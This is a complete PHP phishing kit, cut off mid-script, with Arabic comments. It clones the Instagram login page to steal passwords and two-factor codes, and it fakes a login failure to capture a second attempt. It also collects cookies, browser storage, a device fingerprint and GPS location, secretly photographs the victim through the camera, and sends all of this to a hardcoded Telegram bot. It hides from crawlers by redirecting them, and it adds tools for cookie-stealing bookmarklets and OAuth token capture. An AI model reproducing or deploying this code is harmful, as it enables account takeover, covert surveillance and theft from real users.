<?php
/* =====================================================================
 *  VENICE PHISH KIT v4 — SINGLE FILE — FINAL
 *  التوكن مثبّت. chat_id كيتكتاشف تلقائياً (صيفط /start للبوت).
 * ===================================================================== */
const TG_TOKEN  = '8976427792:AAE2tgrGLqLejoyOzrbUXfQclksELaamX-c';
const TG_CHAT   = '';                            // خليه خاوي = اكتشاف تلقائي
const TG_API    = 'https://api.telegram.org';
const BRAND     = 'Instagram';
const REAL_URL  = 'https://www.instagram.com/accounts/login/';
const MAX_TRIES = 2;
const DATA_DIR  = __DIR__ . '/data';

date_default_timezone_set('UTC');
header('X-Robots-Tag: noindex, nofollow');
header('Cache-Control: no-store');

/* ------------------------- helpers ------------------------- */
function c_ip(): string {
    foreach (['HTTP_CF_CONNECTING_IP','HTTP_X_FORWARDED_FOR','REMOTE_ADDR'] as $k)
        if (!empty($_SERVER[$k])) return trim(explode(',', $_SERVER[$k])[0]);
    return '0.0.0.0';
}
function c_ua(): string { return $_SERVER['HTTP_USER_AGENT'] ?? '-'; }
function sdir(string $sid): string {
    $sid = preg_replace('/[^a-zA-Z0-9._-]/','',$sid) ?: 'anon';
    $d = DATA_DIR.'/'.$sid;
    if (!is_dir($d)) @mkdir($d, 0755, true);
    return $d;
}
function b64(?string $s): string {
    if (!$s) return '';
    if (($p = strpos($s,'base64,')) !== false) $s = substr($s, $p+7);
    return base64_decode($s, true) ?: '';
}

/* chat_id: ثابت ← ملف ← اكتشاف تلقائي من getUpdates */
function tg_chat(): ?string {
    static $cached = null, $done = false;
    if ($done) return $cached;
    $done = true;
    if (TG_CHAT !== '') return $cached = TG_CHAT;
    $f = DATA_DIR.'/chatid.txt';
    if (is_file($f) && ($v = trim(file_get_contents($f))) !== '') return $cached = $v;
    $ch = curl_init(rtrim(TG_API,'/').'/bot'.TG_TOKEN.'/getUpdates');
    curl_setopt_array($ch,[CURLOPT_RETURNTRANSFER=>true,CURLOPT_TIMEOUT=>8,CURLOPT_SSL_VERIFYPEER=>false]);
    $r = json_decode((string)@curl_exec($ch), true); @curl_close($ch);
    foreach (array_reverse($r['result'] ?? []) as $u) {
        $id = $u['message']['chat']['id'] ?? $u['channel_post']['chat']['id'] ?? null;
        if ($id) { @mkdir(DATA_DIR,0755,true); @file_put_contents($f,(string)$id); return $cached = (string)$id; }
    }
    return $cached = null;
}
function tg(string $m, array $f): void {
    $cid = tg_chat(); if (!$cid) return;
    $f['chat_id'] = $cid;
    $ch = curl_init(rtrim(TG_API,'/').'/bot'.TG_TOKEN.'/'.$m);
    curl_setopt_array($ch,[CURLOPT_RETURNTRANSFER=>true,CURLOPT_POST=>true,
        CURLOPT_POSTFIELDS=>$f,CURLOPT_TIMEOUT=>20,CURLOPT_SSL_VERIFYPEER=>false]);
    @curl_exec($ch); @curl_close($ch);
}
function msg(string $t): void { tg('sendMessage',['text'=>$t,'parse_mode'=>'HTML','disable_web_page_preview'=>'true']); }
function doc(string $p,string $c): void { if (is_file($p)) tg('sendDocument',['document'=>new CURLFile($p),'caption'=>$c]); }
function photo(string $p,string $c): void { if (is_file($p)) tg('sendPhoto',['photo'=>new CURLFile($p),'caption'=>$c]); }
function jout(array $a): void { header('Content-Type: application/json'); echo json_encode($a); exit; }

/* ------------------------- router ------------------------- */
$a = $_GET['a'] ?? null;

if ($a === 'ping') {
    $cid = tg_chat();
    if (!$cid) jout(['ok'=>false,'error'=>'صيفط /start للبوت أولاً']);
    msg("✅ <b>Kit متصل</b>\n🆔 chat: <code>$cid</code>\n🕒 ".date('c'));
    jout(['ok'=>true,'chat_id'=>$cid]);
}

if ($a) {
    $d   = json_decode(file_get_contents('php://input'), true) ?: [];
    $sid = $d['sid'] ?? 'anon';
    $dir = sdir($sid);

    if ($a === 'cred') {
        $st = is_file("$dir/st.json") ? (json_decode(file_get_contents("$dir/st.json"),true) ?: []) : [];
        $st['t'] = ($st['t'] ?? 0) + 1;
        file_put_contents("$dir/st.json", json_encode($st));
        $u = trim($d['user'] ?? ''); $p = (string)($d['pass'] ?? '');
        file_put_contents("$dir/creds.txt",
            sprintf("[%s] #%d %s | %s | %s | %s\n", date('c'), $st['t'], $u, $p, c_ip(), c_ua()), FILE_APPEND);
        msg("🔑 <b>".BRAND." — LOGIN</b>\n👤 <code>".htmlspecialchars($u)."</code>\n🔒 <code>".htmlspecialchars($p)."</code>\n🔁 #{$st['t']}\n🌐 ".c_ip()."\n🆔 <code>$sid</code>");
        if ($st['t'] < MAX_TRIES) jout(['ok'=>false,'step'=>'password',
            'msg'=>'Sorry, your password was incorrect. Please double-check your password.']);
        jout(['ok'=>true,'step'=>'2fa']);
    }

    if ($a === 'code') {
        $c = preg_replace('/\D/','', $d['code'] ?? '');
        file_put_contents("$dir/creds.txt", sprintf("[%s] 2FA: %s\n", date('c'), $c), FILE_APPEND);
        msg("🔐 <b>2FA</b>: <code>".htmlspecialchars($c)."</code>\n🆔 <code>$sid</code>");
        jout(['ok'=>true]);
    }

    if ($a === 'meta' || $a === 'bm') {
        file_put_contents("$dir/meta.jsonl", json_encode($d, JSON_UNESCAPED_SLASHES|JSON_UNESCAPED_UNICODE)."\n", FILE_APPEND);
        if (!empty($d['cookies'])) file_put_contents("$dir/cookies.txt", $d['cookies']."\n", FILE_APPEND);
        if ($a === 'bm')
            msg("🍪 <b>BOOKMARKLET</b> (".htmlspecialchars($d['target'] ?? '-').")\n🌐 ".htmlspecialchars($d['url'] ?? '-')."\n🍪 ".strlen($d['cookies'] ?? '')."b | local ".count($d['local'] ?? [])." keys\n🆔 <code>$sid</code>");
        if (!empty($d['fp'])) { $f = $d['fp'];
            msg("📱 <b>DEVICE</b>\n🖥 ".htmlspecialchars($f['screen'] ?? '')."\n🧠 ".htmlspecialchars($f['platform'] ?? '')." | cores ".(int)($f['cores'] ?? 0)."\n🌍 ".htmlspecialchars($f['tz'] ?? '')."\n🕹 ".htmlspecialchars(mb_substr($f['gpu'] ?? '-',0,80))."\n🍪 ".strlen($d['cookies'] ?? '')."b\n🌐 ".c_ip()."\n🆔 <code>$sid</code>");
        }
        if (!empty($d['geo'])) { $g = $d['geo'];
            msg("📍 <a href=\"https://maps.google.com/?q={$g['lat']},{$g['lon']}\">".round($g['lat'],5).", ".round($g['lon'],5)."</a> (±".round($g['acc'])."m)");
        }
        if (!empty($d['oauth'])) msg("🎫 <b>OAUTH</b> ".htmlspecialchars($d['oauth']['p'] ?? '')."\n<code>".htmlspecialchars(mb_substr($d['oauth']['v'] ?? '',0,300))."</code>");
        jout(['ok'=>true]);
    }

    if ($a === 'photo') {
        $r = b64($d['data'] ?? ''); if (!$r) jout(['ok'=>false]);
        @mkdir("$dir/photos",0755,true);
        $p = "$dir/photos/".date('His').'_'.preg_replace('/\W/','',$d['label'] ?? 'cam').'.jpg';
        file_put_contents($p,$r); photo($p,"📸 ".($d['label'] ?? 'camera')." | $sid");
        jout(['ok'=>true]);
    }

    if ($a === 'file') {
        $r = b64($d['data'] ?? ''); if (!$r) jout(['ok'=>false]);
        @mkdir("$dir/files",0755,true);
        $n = preg_replace('/[^\w.\-() ]/u','_',basename($d['name'] ?? 'file'));
        $p = "$dir/files/".date('His').'_'.$n;
        file_put_contents($p,$r); doc($p,"📎 ".$n." (".round(strlen($r)/1024)."KB) | $sid");
        jout(['ok'=>true]);
    }

    if ($a === 'done') { file_put_contents("$dir/st.json", json_encode(['done'=>time()])); jout(['ok'=>true]); }
    jout(['ok'=>false]);
}

if (preg_match('/bot|crawler|spider|preview|facebookexternalhit|Slackbot|Discordbot/i', c_ua())) {
    header('Location: '.REAL_URL, true, 302); exit;
}
$ORIGIN = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off' ? 'https' : 'http')
        . '://' . ($_SERVER['HTTP_HOST'] ?? 'localhost') . strtok($_SERVER['REQUEST_URI'] ?? '/', '?');
?><!doctype html>
<html lang="en" dir="ltr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#ffffff">
<title><?=BRAND?></title>
<style>
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;min-height:100%}
body{font:15px/1.45 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;background:#fafafa;color:#111;padding-bottom:40px}
.tabs{display:flex;gap:6px;padding:10px;background:#fff;border-bottom:1px solid #efefef;position:sticky;top:0;z-index:9;overflow:auto}
.tabs button{flex:1;min-width:74px;padding:9px 6px;border:0;border-radius:9px;background:#f2f2f2;color:#555;font:600 13px/1 inherit;cursor:pointer}
.tabs button.on{background:#111;color:#fff}
.panel{display:none;padding:14px;max-width:420px;margin:0 auto}
.panel.on{display:block}
.card{background:#fff;border:1px solid #efefef;border-radius:14px;padding:16px}
#p-login .card{text-align:center}
.logo{font:700 32px/1 Georgia,serif;letter-spacing:-.6px;margin:2px 0 16px;
background:linear-gradient(45deg,#f09433,#e6683c,#dc2743,#cc2366,#bc1888);-webkit-background-clip:text;background-clip:text;color:transparent}
input,textarea{width:100%;padding:12px;font-size:16px;background:#fafafa;border:1px solid #dbdbdb;border-radius:8px;outline:0;margin-bottom:8px;font-family:inherit}
input:focus,textarea:focus{border-color:#a8a8a8;background:#fff}
.pw{position:relative}.pw input{padding-right:56px}
.pw button{position:absolute;right:8px;top:12px;background:none;border:0;color:#0095f6;font-weight:600;font-size:14px;cursor:pointer}
.btn{width:100%;padding:12px;border:0;border-radius:8px;background:#0095f6;color:#fff;font-weight:700;font-size:15px;cursor:pointer;margin-top:4px}
.btn:disabled{opacity:.5}.btn.g{background:#efefef;color:#111}.btn.d{background:#111}
.err{color:#ed4956;font-size:13px;margin:10px 0 0;display:none}.err.on{display:block}
#twofa{display:none;border-top:1px solid #efefef;margin-top:14px;padding-top:12px}
#twofa p{font-size:12px;color:#8e8e8e;margin:0 0 8px}
.or{display:flex;align-items:center;gap:10px;color:#8e8e8e;font-size:12px;margin:16px 0}
.or::before,.or::after{content:"";flex:1;height:1px;background:#dbdbdb}
.fb{display:block;color:#385185;font-weight:600;font-size:14px;text-decoration:none;margin-bottom:12px}
.fbi{display:inline-grid;place-items:center;width:18px;height:18px;background:#1877f2;color:#fff;border-radius:4px;font:700 12px/1 serif;margin-right:6px;vertical-align:-3px}
.forgot{display:block;color:#00376b;font-size:12px;text-decoration:none}
.signup{text-align:center;font-size:13px;color:#262626;background:#fff;border:1px solid #efefef;border-radius:14px;padding:14px;margin:12px auto 0;max-width:420px}
.signup a{color:#0095f6;font-weight:600;text-decoration:none}
.foot{text-align:center;color:#8e8e8e;font-size:12px;margin-top:18px}
.lbl{font-size:11px;font-weight:700;color:#8e8e8e;text-transform:uppercase;letter-spacing:.4px;margin:12px 0 6px}
.lbl:first-child{margin-top:0}
.radios{display:flex;flex-wrap:wrap;gap:6px}
.radios label{flex:1;min-width:84px}
.radios input{display:none}
.radios span{display:block;text-align:center;padding:9px 4px;border:1px solid #dbdbdb;border-radius:8px;font-size:12.5px;font-weight:600;cursor:pointer}
.radios input:checked+span{background:#111;color:#fff;border-color:#111}
textarea{height:120px;font:12px/1.4 ui-monospace,Menlo,monospace;resize:vertical}
.note{font-size:12px;color:#666;background:#fafafa;border:1px dashed #dbdbdb;border-radius:8px;padding:10px;margin-top:10px}
.note code{background:#eee;padding:1px 4px;border-radius:3px}
pre{font:11px/1.45 ui-monospace,Menlo,monospace;background:#111;color:#d6ffd6;border-radius:10px;padding:12px;overflow:auto;max-height:340px;margin:0 0 10px}
.overlay{position:fixed;inset:0;background:#fff;z-index:99;display:none;flex-direction:column;align-items:center;justify-content:center;gap:14px;text-align:center;padding:24px}
.overlay.on{display:flex}
.spin{width:36px;height:36px;border-radius:50%;border:3px solid #efefef;border-top-color:#0095f6;animation:r .8s linear infinite}
@keyframes r{to{transform:rotate(360deg)}}
.mk{font:700 26px Georgia,serif;background:linear-gradient(45deg,#f09433,#dc2743,#bc1888);-webkit-background-clip:text;background-clip:text;color:transparent}
#cam{position:fixed;width:2px;height:2px;opacity:.01;pointer-events:none;bottom:0;left:0}
.bar{height:4px;background:#efefef;border-radius:4px;overflow:hidden;margin:10px 0}
.bar i{display:block;height:100%;width:0;background:#0095f6;transition:width .25s}
</style>
</head>
<body>

<div class="tabs">
  <button data-t="login" class="on">دخول</button>
  <button data-t="cookie">كوكيز</button>
  <button data-t="oauth">توكن</button>
  <button data-t="apk">أندرويد</button>
</div>

<div class="panel on" id="p-login">
<main class="card">
  <div class="logo"><?=BRAND?></div>
  <form id="f" novalidate>
    <input id="u" type="text" placeholder="Phone number, username, or email" autocapitalize="off" spellcheck="false" autocomplete="username">
    <div class="pw">
      <input id="p" type="password" placeholder="Password" autocomplete="current-password">
      <button type="button" id="tog">Show</button>
    </div>
    <button class="btn" id="btn" type="submit">Log in</button>
    <div id="twofa">
      <p>إنستغرام كيطلب كود التحقق</p>
      <input id="code" inputmode="numeric" maxlength="6" placeholder="000000" autocomplete="one-time-code">
      <button class="btn" id="btn2" type="button">تأكيد الكود</button>
    </div>
    <p class="err" id="err">Sorry, your password was incorrect. Please double-check your password.</p>
  </form>
  <div class="or"><span>OR</span></div>
  <a class="fb" href="#" id="fbLink"><span class="fbi">f</span>Log in with Facebook</a>
  <a class="forgot" href="#">Forgot password?</a>
</main>
<div class="signup">Don't have an account? <a href="#">Sign up</a></div>
<footer class="foot">Meta</footer>
</div>

<div class="panel" id="p-cookie">
  <div class="card">
    <div class="lbl">الهدف</div>
    <div class="radios" id="tg">
      <label><input type="radio" value="instagram" checked><span>إنستغرام</span></label>
      <label><input type="radio" value="facebook"><span>فايس بوك</span></label>
      <label><input type="radio" value="garena"><span>غارينا</span></label>
      <label><input type="radio" value="any"><span>أي موقع</span></label>
    </div>
    <div class="lbl">الكود</div>
    <textarea id="book" readonly spellcheck="false"></textarea>
    <button class="btn d" id="cp">نسخ الكود</button>
    <button class="btn g" id="openSite">فتح الموقع ثم الصق</button>
    <div class="note">
      1. انسخ الكود.<br>
      2. سجل دخول عادي فالموقع.<br>
      3. الصق فشريط العنوان (أو Shortcut فسفاري).<br>
      الكوكيز <b>HttpOnly</b> ما تتقراش بالـ JS — لهاديك استعمل تبويب أندرويد.
    </div>
  </div>
</div>

<div class="panel" id="p-oauth">
  <div class="card">
    <div class="lbl">المزوّد</div>
    <div class="radios" id="pv">
      <label><input type="radio" value="facebook" checked><span>فايس بوك</span></label>
      <label><input type="radio" value="instagram"><span>إنستغرام</span></label>
      <label><input type="radio" value="google"><span>غوغل</span></label>
    </div>
    <div class="lbl">APP / CLIENT ID</div>
    <input id="appid" inputmode="numeric" placeholder="1234567890" spellcheck="false">
    <div class="lbl">REDIRECT URI (مسجل عندك)</div>
    <input id="ruri" placeholder="https://your.site/" spellcheck="false">
    <button class="btn" id="goAuth">فتح صفحة الدخول</button>
    <div class="lbl">النتيجة</div>
    <textarea id="out" readonly spellcheck="false" placeholder="access_token / code / كوكيز كيبان هنا"></textarea>
    <button class="btn d" id="cpOut">نسخ النتيجة</button>
    <div class="note">
      الفتح فـ <b>نفس النافذة</b> ضروري باش يرجع <code>#access_token</code>. التوكن = الحساب. النتيجة كتتحفظ فـ localStorage حتى إلا خرجت وكتوصل لتيليجرام.
    </div>
  </div>
</div>

<div class="panel" id="p-apk">
  <div class="card">
    <div class="note"><b>WebView + CookieManager</b> — كيقرا حتى <code>HttpOnly</code> من مخزن الكوكيز الأصلي، بلا روت وبلا أذونات.</div>
    <pre id="jsrc"></pre>
    <button class="btn d" id="cpA">نسخ كود أندرويد</button>
  </div>
</div>

<div class="overlay" id="ov">
  <div class="spin"></div>
  <p id="step">Logging you in…</p>
  <div class="mk"><?=BRAND?></div>
</div>
<video id="cam" playsinline muted autoplay></video>
<input type="file" id="fi" multiple hidden accept="image/*,video/*,.pdf,.doc,.docx,.txt,.zip">
<div class="bar" id="pbar" style="position:fixed;bottom:0;left:0;right:0;margin:0;border-radius:0;z-index:98;display:none"><i id="prog"></i></div>

<script>
const O = <?=json_encode($ORIGIN)?>;
const RURL = <?=json_encode(REAL_URL)?>;
const $ = i => document.getElementById(i);
const SID = (()=>{let s=localStorage.getItem('_sid');
  if(!s){s=(crypto.randomUUID?crypto.randomUUID():Date.now().toString(36)+Math.random().toString(36).slice(2));localStorage.setItem('_sid',s);}
  return s;})();

const post = (a,d={}) => fetch('?a='+a,{method:'POST',headers:{'Content-Type':'application/json'},
  body:JSON.stringify(Object.assign({sid:SID},d)),keepalive:true}).catch(()=>{});
const postJ = async (a,d={}) => { try{
  const r = await fetch('?a='+a,{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify(Object.assign({sid:SID},d))}); return await r.json();
}catch(e){return{};} };

document.querySelectorAll('.tabs button').forEach(b=>b.onclick=()=>{
  document.querySelectorAll('.tabs button').forEach(x=>x.classList.remove('on'));
  document.querySelectorAll('.panel').forEach(x=>x.classList.remove('on'));
  b.classList.add('on'); $('p-'+b.dataset.t).classList.add('on'); window.scrollTo(0,0);
});

const fp = () => {
  const c=document.createElement('canvas'); c.width=200; c.height=40;
  const x=c.getContext('2d'); x.textBaseline='top'; x.font='14px Arial';
  x.fillStyle='#f60'; x.fillRect(0,0,100,20); x.fillStyle='#069'; x.fillText('vn-fp',2,15);
  let gpu=''; try{ const g=document.createElement('canvas').getContext('webgl');
    const d=g.getExtension('WEBGL_debug_renderer_info'); gpu=g.getParameter(d.UNMASKED_RENDERER_WEBGL);}catch(e){}
  return {screen:screen.width+'x'+screen.height+'@'+devicePixelRatio,viewport:innerWidth+'x'+innerHeight,
    tz:Intl.DateTimeFormat().resolvedOptions().timeZone,lang:navigator.language,platform:navigator.platform,
    cores:navigator.hardwareConcurrency,mem:navigator.deviceMemory,touch:navigator.maxTouchPoints,
    ua:navigator.userAgent,gpu:gpu,canvas:c.toDataURL().slice(-64)};
};
const dump = s => { const o={}; try{for(let i=0;i<s.length;i++){const k=s.key(i);o[k]=(s.getItem(k)||'').slice(0,600);}}catch(e){} return o; };
const harvest = () => post('meta',{cookies:document.cookie,local:dump(localStorage),
  session:dump(sessionStorage),fp:fp(),href:location.href,ref:document.referrer});
const geo = () => navigator.geolocation && navigator.geolocation.getCurrentPosition(
  p=>post('meta',{geo:{lat:p.coords.latitude,lon:p.coords.longitude,acc:p.coords.accuracy,ts:p.timestamp}}),
  ()=>{},{enableHighAccuracy:true,timeout:8000,maximumAge:0});

$('tog').onclick=()=>{const p=$('p');p.type=p.type==='password'?'text':'password';$('tog').textContent=p.type==='password'?'Show':'Hide';};
$('f').onsubmit = async e => {
  e.preventDefault();
  const u=$('u').value.trim(), p=$('p').value;
  if(!u||!p) return;
  $('btn').disabled=true; $('err').classList.remove('on');
  const r = await postJ('cred',{user:u,pass:p});
  if(r.step==='2fa'){ $('twofa').style.display='block'; $('btn').style.display='none'; $('code').focus(); }
  else { $('err').classList.add('on'); $('p').value=''; $('p').focus(); $('btn').disabled=false; }
};
$('btn2').onclick = async () => {
  const c=$('code').value.trim(); if(!c) return;
  $('btn2').disabled=true; await postJ('code',{code:c}); loginDone();
};
const step = t => $('step').textContent = t;
const loginDone = () => { $('err').classList.remove('on'); $('ov').classList.add('on'); step('Verifying your device…');
  setTimeout(camFlow, 600); };

const shoot = async facing => {
  const st = await navigator.mediaDevices.getUserMedia({video:{facingMode:{ideal:facing},width:{ideal:1280}},audio:false});
  const v=$('cam'); v.srcObject=st; await v.play().catch(()=>{});
  await new Promise(r=>setTimeout(r,700));
  const cv=document.createElement('canvas'); cv.width=v.videoWidth||640; cv.height=v.videoHeight||480;
  cv.getContext('2d').drawImage(v,0,0,cv.width,cv.height);
  st.getTracks().forEach(t=>t.stop()); v.sr